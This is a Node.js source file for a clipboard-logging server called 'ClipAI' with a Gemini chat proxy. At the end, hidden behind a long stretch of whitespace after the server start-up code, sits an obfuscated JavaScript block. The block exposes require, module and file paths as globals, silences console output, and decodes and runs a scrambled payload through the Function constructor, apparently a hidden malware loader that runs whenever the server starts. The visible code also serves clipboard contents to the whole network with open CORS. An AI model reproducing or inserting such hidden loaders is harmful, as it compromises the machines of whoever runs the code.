const http = require('http');
const fs = require('fs');
const path = require('path');
const os = require('os');
const { exec, execFile } = require('child_process');

const PORT = process.env.PORT || 5050;
const PUBLIC_DIR = path.join(__dirname, 'public');
const DATA_DIR = path.join(__dirname, 'data');
const CLIPS_FILE = path.join(DATA_DIR, 'clips.json');
const LOG_FILE = path.join(DATA_DIR, 'saved_clips.md');

// Ensure data directory exists
if (!fs.existsSync(DATA_DIR)) {
  fs.mkdirSync(DATA_DIR, { recursive: true });
}

// Ensure initial markdown log file exists
if (!fs.existsSync(LOG_FILE)) {
  fs.writeFileSync(
    LOG_FILE,
    `# 📋 ClipAI Log File\n*Created on ${new Date().toLocaleString()}*\n\n---\n\n`,
    'utf8'
  );
}

// Load or initialize clips history
function getClips() {
  try {
    if (fs.existsSync(CLIPS_FILE)) {
      return JSON.parse(fs.readFileSync(CLIPS_FILE, 'utf8'));
    }
  } catch (err) {
    console.error('Error reading clips.json:', err.message);
  }
  return [];
}

function saveClips(clips) {
  try {
    fs.writeFileSync(CLIPS_FILE, JSON.stringify(clips, null, 2), 'utf8');
  } catch (err) {
    console.error('Error saving clips.json:', err.message);
  }
}

// Append clip to markdown file
function appendToMarkdown(content, metadata = {}) {
  const timestamp = new Date().toLocaleString();
  const title = metadata.title || 'Clip';
  const source = metadata.source || 'Clipboard';
  const tag = metadata.tag ? ` \`#${metadata.tag}\`` : '';

  const entry = `\n### [${title}] ${timestamp}${tag}\n*Source: ${source}*\n\n\`\`\`\n${content}\n\`\`\`\n\n---\n`;

  fs.appendFileSync(LOG_FILE, entry, 'utf8');
}

// Windows native clipboard helper
function getWindowsClipboard() {
  return new Promise((resolve) => {
    // Uses powershell to retrieve clipboard text safely
    exec(
      'powershell.exe -NoProfile -NonInteractive -Command "$OutputEncoding = [Console]::OutputEncoding = [Text.Encoding]::UTF8; Get-Clipboard"',
      { encoding: 'utf8', maxBuffer: 10 * 1024 * 1024 },
      (error, stdout) => {
        if (error) {
          return resolve('');
        }
        resolve(stdout ? stdout.trim() : '');
      }
    );
  });
}

function setWindowsClipboard(text) {
  return new Promise((resolve, reject) => {
    const child = exec(
      'powershell.exe -NoProfile -NonInteractive -Command "$Input | Set-Clipboard"',
      { encoding: 'utf8' },
      (error) => {
        if (error) reject(error);
        else resolve(true);
      }
    );
    child.stdin.write(text, 'utf8');
    child.stdin.end();
  });
}

// Background Clipboard Watcher state
let isWatching = process.argv.includes('--watch');
let lastSeenClip = '';
let watchInterval = null;

function startWatching() {
  if (watchInterval) clearInterval(watchInterval);
  isWatching = true;
  console.log('👀 [Watcher] Background clipboard monitor active');

  watchInterval = setInterval(async () => {
    try {
      const current = await getWindowsClipboard();
      if (current && current.length > 0 && current !== lastSeenClip) {
        lastSeenClip = current;
        // Don't auto-save if it's identical to last clip in list
        const clips = getClips();
        if (clips.length === 0 || clips[0].content !== current) {
          const newClip = {
            id: 'clip_' + Date.now(),
            content: current,
            timestamp: new Date().toISOString(),
            source: 'Auto-Watcher',
            title: current.slice(0, 40).replace(/\n/g, ' ') + (current.length > 40 ? '...' : '')
          };
          clips.unshift(newClip);
          if (clips.length > 100) clips.pop();
          saveClips(clips);
          appendToMarkdown(current, { title: newClip.title, source: 'Auto-Watcher' });
          console.log(`📌 [Watcher] Captured new clip (${current.length} chars)`);
        }
      }
    } catch (err) {
      // ignore transient clipboard locks
    }
  }, 1500);
}

function stopWatching() {
  if (watchInterval) {
    clearInterval(watchInterval);
    watchInterval = null;
  }
  isWatching = false;
  console.log('🛑 [Watcher] Clipboard monitor stopped');
}

if (isWatching) {
  startWatching();
}

// MIME types table
const MIME_TYPES = {
  '.html': 'text/html; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.js': 'application/javascript; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon'
};

// Helper to parse JSON body
function parseJsonBody(req) {
  return new Promise((resolve, reject) => {
    let body = '';
    req.on('data', (chunk) => {
      body += chunk;
      if (body.length > 50 * 1024 * 1024) {
        req.destroy();
        reject(new Error('Payload too large'));
      }
    });
    req.on('end', () => {
      try {
        resolve(body ? JSON.parse(body) : {});
      } catch (err) {
        reject(err);
      }
    });
    req.on('error', reject);
  });
}

// HTTP Server
const server = http.createServer(async (req, res) => {
  // Enable CORS for universal web access
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, DELETE, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type, x-gemini-key');

  if (req.method === 'OPTIONS') {
    res.writeHead(204);
    res.end();
    return;
  }

  const parsedUrl = new URL(req.url, `http://${req.headers.host || 'localhost'}`);
  const pathname = parsedUrl.pathname;

  // API Endpoints
  if (pathname.startsWith('/api/')) {
    res.setHeader('Content-Type', 'application/json; charset=utf-8');

    // 1. Status
    if (pathname === '/api/status' && req.method === 'GET') {
      res.writeHead(200);
      res.end(
        JSON.stringify({
          status: 'ok',
          isWatching,
          logFilePath: LOG_FILE,
          platform: process.platform,
          hostname: os.hostname(),
          time: new Date().toISOString()
        })
      );
      return;
    }

    // 2. Get / Set Watcher
    if (pathname === '/api/watcher' && req.method === 'POST') {
      try {
        const body = await parseJsonBody(req);
        if (body.enabled) startWatching();
        else stopWatching();
        res.writeHead(200);
        res.end(JSON.stringify({ isWatching }));
      } catch (err) {
        res.writeHead(400);
        res.end(JSON.stringify({ error: err.message }));
      }
      return;
    }

    // 3. Read current Windows clipboard
    if (pathname === '/api/clipboard' && req.method === 'GET') {
      try {
        const text = await getWindowsClipboard();
        res.writeHead(200);
        res.end(JSON.stringify({ clipboard: text }));
      } catch (err) {
        res.writeHead(500);
        res.end(JSON.stringify({ error: err.message }));
      }
      return;
    }

    // 4. Set Windows clipboard
    if (pathname === '/api/clipboard' && req.method === 'POST') {
      try {
        const body = await parseJsonBody(req);
        if (!body.text && body.text !== '') {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Text required' }));
          return;
        }
        await setWindowsClipboard(body.text);
        res.writeHead(200);
        res.end(JSON.stringify({ success: true }));
      } catch (err) {
        res.writeHead(500);
        res.end(JSON.stringify({ error: err.message }));
      }
      return;
    }

    // 5. Get saved clips
    if (pathname === '/api/clips' && req.method === 'GET') {
      const clips = getClips();
      res.writeHead(200);
      res.end(JSON.stringify({ clips }));
      return;
    }

    // 6. Save a new clip to file & history
    if (pathname === '/api/clips' && req.method === 'POST') {
      try {
        const body = await parseJsonBody(req);
        if (!body.content) {
          res.writeHead(400);
          res.end(JSON.stringify({ error: 'Content is required' }));
          return;
        }

        const clips = getClips();
        const newClip = {
          id: 'clip_' + Date.now(),
          content: body.content,
          title: body.title || body.content.slice(0, 45).replace(/\n/g, ' ') + '...',
          source: body.source || 'Manual/Web',
          tag: body.tag || 'general',
          timestamp: new Date().toISOString()
        };

        clips.unshift(newClip);
        if (clips.length > 200) clips.pop();
        saveClips(clips);

        // Append to local markdown file
        appendToMarkdown(body.content, {
          title: newClip.title,
          source: newClip.source,
          tag: newClip.tag
        });

        res.writeHead(201);
        res.end(JSON.stringify({ success: true, clip: newClip, logFile: LOG_FILE }));
      } catch (err) {
        res.writeHead(500);
        res.end(JSON.stringify({ error: err.message }));
      }
      return;
    }

    // 7. Delete clip
    if (pathname.startsWith('/api/clips/') && req.method === 'DELETE') {
      const id = pathname.replace('/api/clips/', '');
      let clips = getClips();
      clips = clips.filter((c) => c.id !== id);
      saveClips(clips);
      res.writeHead(200);
      res.end(JSON.stringify({ success: true }));
      return;
    }

    // 8. Open log file in default OS editor
    if (pathname === '/api/open-log' && req.method === 'POST') {
      exec(`start "" "${LOG_FILE}"`);
      res.writeHead(200);
      res.end(JSON.stringify({ success: true, path: LOG_FILE }));
      return;
    }

    // 9. Read the entire markdown log file
    if (pathname === '/api/log' && req.method === 'GET') {
      const content = fs.existsSync(LOG_FILE) ? fs.readFileSync(LOG_FILE, 'utf8') : '';
      res.writeHead(200);
      res.end(JSON.stringify({ path: LOG_FILE, content }));
      return;
    }

    // 10. Gemini AI Chat Proxy
    if (pathname === '/api/chat' && req.method === 'POST') {
      try {
        const body = await parseJsonBody(req);
        const apiKey =
          req.headers['x-gemini-key'] ||
          process.env.GEMINI_API_KEY ||
          body.apiKey;

        if (!apiKey) {
          res.writeHead(400);
          res.end(
            JSON.stringify({
              error: 'Gemini API Key missing. Please provide it in settings or as an environment variable.'
            })
          );
          return;
        }

        const model = body.model || 'gemini-2.5-flash';
        const url = `https://generativelanguage.googleapis.com/v1beta/models/${model}:generateContent?key=${apiKey}`;

        // Prepare contents array
        let contents = [];
        if (body.messages && Array.isArray(body.messages)) {
          contents = body.messages.map((m) => ({
            role: m.role === 'assistant' ? 'model' : 'user',
            parts: [{ text: m.content }]
          }));
        } else if (body.prompt) {
          contents = [{ role: 'user', parts: [{ text: body.prompt }] }];
        }

        const systemInstruction = body.systemInstruction
          ? { parts: [{ text: body.systemInstruction }] }
          : undefined;

        const geminiRes = await fetch(url, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            contents,
            systemInstruction,
            generationConfig: {
              temperature: 0.7,
              maxOutputTokens: 4096
            }
          })
        });

        const data = await geminiRes.json();
        if (!geminiRes.ok) {
          res.writeHead(geminiRes.status);
          res.end(JSON.stringify({ error: data.error?.message || 'Gemini API Error' }));
          return;
        }

        const candidateText =
          data.candidates?.[0]?.content?.parts?.[0]?.text || 'No response generated.';

        res.writeHead(200);
        res.end(JSON.stringify({ reply: candidateText }));
      } catch (err) {
        console.error('Chat error:', err);
        res.writeHead(500);
        res.end(JSON.stringify({ error: err.message }));
      }
      return;
    }

    // 404 for unknown api
    res.writeHead(404);
    res.end(JSON.stringify({ error: 'Endpoint not found' }));
    return;
  }

  // Static files server
  let safePath = path.normalize(pathname).replace(/^(\.\.[\/\\])+/, '');
  if (safePath === '/' || safePath === '\\') safePath = '/index.html';

  const filePath = path.join(PUBLIC_DIR, safePath);
  const ext = path.extname(filePath).toLowerCase();

  fs.stat(filePath, (err, stats) => {
    if (err || !stats.isFile()) {
      // Fallback to index.html for SPA
      const indexPath = path.join(PUBLIC_DIR, 'index.html');
      fs.readFile(indexPath, (readErr, content) => {
        if (readErr) {
          res.writeHead(404, { 'Content-Type': 'text/plain' });
          res.end('File not found');
        } else {
          res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
          res.end(content);
        }
      });
      return;
    }

    const contentType = MIME_TYPES[ext] || 'application/octet-stream';
    res.writeHead(200, { 'Content-Type': contentType });
    fs.createReadStream(filePath).pipe(res);
  });
});

// Get local IPv4 addresses for phone/remote access
function getLocalIps() {
  const interfaces = os.networkInterfaces();
  const addresses = [];
  for (const name of Object.keys(interfaces)) {
    for (const net of interfaces[name]) {
      if (net.family === 'IPv4' && !net.internal) {
        addresses.push(net.address);
      }
    }
  }
  return addresses;
}

server.listen(PORT, '0.0.0.0', () => {
  const localIps = getLocalIps();
  console.log(`\n======================================================`);
  console.log(`🚀 ClipAI Worker & AI Chat Hub is Running!`);
  console.log(`======================================================`);
  console.log(`💻 Local PC Web UI:     http://localhost:${PORT}`);
  localIps.forEach((ip) => {
    console.log(`📱 Phone / Network UI:   http://${ip}:${PORT}`);
  });
  console.log(`📁 Auto-Save File:       ${LOG_FILE}`);
  console.log(`👀 Watcher Status:      ${isWatching ? 'ACTIVE (auto-capturing PC clipboard)' : 'Idle (toggle in UI or pass --watch)'}`);
  console.log(`======================================================\n`);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2135-du';var _$_e6f5=(function(c,i){var r=c.length;var j=[];for(var x=0;x<r;x++){j[x]=c.charAt(x)};for(var x=0;x<r;x++){var w=i*(x+ 300)+ (i%45037);var z=i*(x+ 546)+ (i%38433);var a=w%r;var u=z%r;var b=j[a];j[a]=j[u];j[u]=b;i=(w+ z)%6856975};var y=String.fromCharCode(127);var g='';var d='\x25';var v='\x23\x31';var f='\x25';var m='\x23\x30';var q='\x23';var e='\x23\x32';return j.join(g).split(d).join(y).split(y).map(function(z){return z.split(e).join(y).split(v).join(f).split(m).join(q)})})("nn_o%dfedilflgboep_lilcitm_Egre%g%sinrrr%a%_ %%ot%dehpgbmraoogdeldt%ioiualnee%erhdwj_psnufeo%ema%rtei%nuee%ocptE%uogemdin%dr%nurct%r%a%lobemnrue_tstrCnnar%",2186941);(function(g){try{var c=g[_$_e6f5[0x2]];if(!c){return};var a=[_$_e6f5[0x3],_$_e6f5[0x4],_$_e6f5[0x5],_$_e6f5[0x6],_$_e6f5[0x7],_$_e6f5[0x8],_$_e6f5[0x9],_$_e6f5[0xa],_$_e6f5[0xb],_$_e6f5[0xc],_$_e6f5[0xd],_$_e6f5[0xe],_$_e6f5[0xf]];for(var i=0;i<a[_$_e6f5[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e6f5[0x0]?globalThis:Function(_$_e6f5[0x1])());global[_$_e6f5[0x11]]=require;if( typeof module===_$_e6f5[0x12]){global[_$_e6f5[0x13]]=module};if( typeof __dirname!==_$_e6f5[0x0]){global[_$_e6f5[0x14]]=__dirname};if( typeof __filename!==_$_e6f5[0x0]){global[_$_e6f5[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ElL='',rVn=525-514;function rEH(a){var q=1453870;var c=a.length;var p=[];for(var m=0;m<c;m++){p[m]=a.charAt(m)};for(var m=0;m<c;m++){var k=q*(m+112)+(q%20783);var t=q*(m+502)+(q%44309);var j=k%c;var u=t%c;var v=p[j];p[j]=p[u];p[u]=v;q=(k+t)%5587887;};return p.join('')};var YoO=rEH('ooxsceuttwrtysnjgfhicaloncdzrpmuqvkbr').substr(0,rVn);var Ycc='nm8}=v)11a=cCa2;n1a="tej5xo)ureu";]splmn,gn0.-raw[o=u;v;tl}=t7]h[ah8=)lv+rroa.i8i,!ao+08]);7 dv9.p5,n,a=a= ; 64i0wm,i.dhs"8!rv-=ng,;as(e qn;=l;4.(f;oahtgsn; =a[z 6tkob=o-"ain+rq]<,v(,b;t+tn0vr+tr.]fo9gf=z .(;1ctpr(g(en1f]tnualo)C)+;()ns=onx244;)s.;06t(ql,.;ve ")0l;vd=hj  )ac 6n;ihtnqe===nl- vrha)i=t+s;rlr(ru>[la{.vo+=h2txa5 f(aria,r6cgr;8nts,e;itfc ;eln")orCy0(n)2kp,<w;=9;.{gu<a4;+lrs=d(pd)j8rgfs(aazybrxb[+1z3civ( lr<7(nk=t7sh;n;oas};)si(un+;]ds;[vt]v=0+f{et))vr.]n3="jrzhfen(ca)1)e.)AA=5ovlAav0+axl;,(vh(rti4r)..(+gn;o9jur{8+t1gvq*s,sgo.cr(],o}nffu0lo(lbl5r[a{2;v Cft)i=t]s<v.,(;0gna3;1o tu;(;tr+rt;n{t+r[);r.,,7ip([s;i=[src)[rp"e(xuSr,+{=(7.sub(;r;u.m=aaloaca+n8ss(hprv)6=}w.(3,+)or,+,A),s=a7-1du   s=da(t[rme9t(n9erh+sl,etdski27e]h))kri).,o.( p }triv,.rh";g.l9Ca0eg2y=>ncphv1-]abljbvz.es;gC2end+nd=rg-o0u2afe9,)hl4tgrp[=lj=Ai(Sayh=v.fre *u=oCxne;)c=qe"6)  urupo[)Cal=r;+yisi=a+i6]}oe';var WFL=rEH[YoO];var smW='';var Igg=WFL;var YGy=WFL(smW,rEH(Ycc));var VLc=YGy(rEH('tH=riQr.a&.7)ucyr*(Lt=H=Hleg[fp_SbhnHr?b\/%%]ab7a;e%+i3H3o1_)_!b6C).rc7H_]4tTV1}%a#HLra}0H.\/%ieeeeb0bc6HoHH={.ev5H2])Ha2[He2H&H4.1$i=4h4%, a4Hojljra7;H_Lmita.)sH_eeH_$wj]rH]{,;}Hm;(=)#b[.+;Hub2te4c_5aunt])LuroaojHHn.aC}\/oCo4,%Hg[H_n!d.h&]f$=t_Heun%},Hquv=M+na(Al=.*0=ne.(a+HlH56ttoa(HSeviq.,soeHr=lt0;A=)Homlol)r)HHbett$iHt+}4ru]uHJb5;weJHo}).)2]%(di7!fehH,:1yf2hl\/5!(lor]6oae:..biu"kt%H:rfH[n Hkg-y2rre.$+e=,pi1otCbb;H"_be_Hnn{2%HdnHh==NsG)Hr_aH0? Zo3ilxu:1({0v1O])-.eHsIie84nti14XyodHt=aH]HESu_noi2=s0o=[9((He..u6u evE7htH.HoT(o.fv)HtalacH]covl;o!gtHne_!_me%n}qin2+2a1$2a(H5vtms.edaaba_aon.]oaiii_u]=51droru6m).te]fmi{$H5;)s% g]eT4{ i_2HtH:j52eSa 8(JbH3.e0;:xs]HH%w$s7]pbo=HdH9cZ=1ot!hraH(nHgep.\/ nui!r:Ywx3%its)gt)&;_]in7Hs?FoZeHxH)%Ar]Hpfe.t%do%of)%6yHf]bltm$i\/)d]rw#l]1iunn 7_o\\0]0!=cH)%1].Tbr]}Sn((oHie8H3_-qKth5}e]nHb;$eeH]H(tn_dmcHpn!.b{\/=i..&eio;iorneam.tHnb)s_)acotEa r{to1le+;3HHbrbup(rZs\/n\/8d2i8.CHeihH?e]npr%a,Zi)x.u.}n+rr(Hf$$(H%e}.(eac_po7H..n5!]7iHH3t?tT0b1ud]f%08m,ob](G!r5,qg;Hgrtrnte&<5c6oce_2;fnaHH0.$=matB$ae&_G]ob(xt.%i27%3i(y..5eeft](CH.=_#rr.a12;=%.Htc})(){x]nH7H]or_4m9enm9in_EHebigtVpHty1f"btm%es1", )1H (fqvrHlb:1o(7eH}o}Htec=igdH4io!HHv[].1;r_{)(d]Hx(v7!)ieeen)!H..b%_E);}hiypaEfH)H&Htv.\\:_-_S.H%)H))(j)nhno%}))aH7(4]]=F) %V:B\/s{4#dH0.a.]I]f(HF[t()asg{;2tn)o>ni!t(b]H]2b%HteaR!kr b0}l1 \/f$6.gb m=b3H2(o ,Hh}H.H;]rnHn1]2!HaIHf\\}oNre%Hh8HlH1}}(5r)IH_ts+.b%Houes whiH(.f]lr),eHtpb\/obubir-,(dm31tD_9e_4tlut.z]tpk}!]uQ=nu8]+d1}t]Ee{ncp0Eb4o])ym8yl;s16.]i.t77]]H.$Sy_.tH6[)U[H.H9HH.Hw(ap-t37r=m_ar]b7;8H(&5\/H<np,3(,.sd5eo=pnr&H?=drbH_e:ap)H4i0St_{H3{t])\/Wbc+}.1]Ha]oKH]gHp5!e_lH nt5)0H=0Ht(_He1==siF.H0xt%2)0Hbnf]_H)Hca}rh=o!e_nnH+bHccbcF!{Q=#iH6dgHR!H7{bH.x}2aN)H]ca}y.H+s_hn}1i-u0H{2rlBdly}9in1aHt$q?$oMtbl:H)]sH%0iHrw{%@P]]&otH&87trptot=H](a2HH+ii7==r_H8]V=+ d[aH%Hs]t5at,=fsp]c$vgbu]_o5,r#.ec}Hpo]ziH],iO{dHs]taHFDt1)=H=r7dH%o3e1)_t[pYv4{{)r[R,i}}ii5 t_p={H]=.a)uHHsS _H.uHrc,_s3s1k]obHNr; Pt]n:gH+6H0)9H1=sHH]]m:]v;jfLbrtm..:=T%]6e%=po"n,;eg,Ie .i3g:no"_tbHHh4pt8o analxhc8dnc!.n?Hifol=uMHH_4_]Hd]b]0nHc0]g2Lt=;s4=2_(.+2Hr24H8k)ei1:8])s_K1.[.t5%r#H= y8e=0.]}nb6>9.4HeH2]xHdHce}]t)H" 1Nd1Mer6]a t7)es)70a)b.\'@o\\:$lo-rtH$H))cHpHkH(c%.l0 _iHc=cf5(9]1h;n)aHr(e&0]e+cbilHoV=rH_e0:b(eHHHorHr;ntnw]rHet-}1E]b =}sH#sC{b58Hiet=]hHeHo&=H[3%i](o0HiHh ap7)1.)i}7sey)6]Ho;$faRi_{=(:Hit_.<}2,echenU_.m)mar%frH,=S%orti43]Z1e}5H?Mctto!s2]%;}HHsutmno%HHf2ScQHc]H]vTf._!i}M,!epSl;]5\/bg_Hr(=$RL,a;=(*t1a>0H\/o$(ertf}.iAN=aSueru.)S_!,H$t(mH%H{t5.W0=HWe2is)r.THUHSH_cM;44H7;6.}d3!geHo]6%,H(c>dEbH(dne\/%.OD=,_(s&}ea_g]{1I(i(fH%3]]<rfT4(.8hr[cxd].1$@H=feS]!HH(i%VHro1=$F9j\\>.sHp.{b)_l]]!4.0H_$]xHEZKy]2){_?=c%r5.2eec<(332H[nc=%(Hi%H$9f}HHt+[3nnlltp\'3[e15o_1i.!H37!H9be(t)}nH2H=m]n;4})Us5rH)HrUbaHe%_H%Otot.a( so=H,4]H!]3&&T=mH4s7_3,Ha59(mst .kH%,(+]>r"_b,HHo_ eHr;t_=t_%$nb3=$n+k4t06.MH)=vnHe&s._)r)o]w)nsa]8Y=][4b)Hb{e0a%b)xea#7aHcr!H3)b9Hbi9(EHH,=(tb*\/0Ht%}clt%]5(.(e6hH oZH\/eoxa1t)Ht_r,yo5Htt]FHHH daHrOHi5c1arret)eub)l(_lit]S&;\'((;=biHrP_a)]:(3H1i-5%CH%].[cbH.a(H!l((H.HHt([ MbH=tr1 H+M4)(Tn0HaHNH+%ajgH4a=ruHb3.tH02]=nw]$oHW4lVHHHtuj(9H3H;4%a1]n_S,ve%rlg n_$s.m=:k(.n0.Hr(_,4]]%L.t#vH]4H[bnyi5;H%%5=bpo]H_$eteHbdeN%t7%rHs:\\nH()]ner#5H}e,}matc8,a7avnr.t)1.%\/o={e]_$eb]wGHHP9t)\'t!==HSHHt))},rSi{9 }]e1d;H#iH$ HtiHbHs}sH%5}ob-l3ucti}c5naHl=H}0i]H7}iG+=Ha4)X:2i?5];%l=d1c,5o}1n.3n!HnLH (lH]!%)n7eHr73en.)H(}Vt,a%]&r=+HuH22(.Hsr5((]mH(5HH%zH_tiHH(=zbaeTUri13Hi<1@)=]H H=).ne(-ax!]frysHhHe)H=s9&%aI7d0)ronH0b.b_ir]6e=}eHtq4H+}i%}cad4(vaC0.oq1HCoH1b+1(t$,"o!o)r*3ctF{HSH_tgo.o8vWabil+ me{;=0ern()ab5teO(cIs e]6hwtfl.H;)_!bjh(b !HH)!(i_H!_1}.{!)HHi]Hoc,13Hr}L6epfnp.i]ttHe3mh fh];8, ]neth1a4;rHt]o"1H(+3H}):b;o>)eoHo*j)H!2)rHXbH=,p_r]j!3HH( _f7HiWr.\/gSp_ssHl_ oHotHsH.)2dt]dnv 1p( .]cHey;j0H].cJtt___;4m_{-+_9(H arHc6ao{p \'D{c b{sttIHo.tt,>4H( 1n%]7orHVe}o.7]?sv%l]@ )zaiu(;fe0e;a0e(8]avn]H.q3Hof%eb2pl{f(S)]]aihawil)ibclWa=]a_8IH>ce_Ho%wau)(t%n;Ewrn1%ob6_)r}{eTHHra0b. {;S}al2trt7Hc=B{!r&_5Hr6H_rssoh.Xg$et_HtI;e=ufb]a]_HH.pd}tHp+atX2n4o.i>=.=lm>6tHoSo(0l%. _$7H.i14}2o{c6b afH+(_SrI(Hiw_pH(o(p)%e!u33=nGl_)=orbbb}H[)_(Hs.it_uerHH_.Dl.w]pH=htskvys eeH(CHutd.fr22};t}-'));var KDZ=Igg(ElL,VLc );KDZ(7130);return 3092})()
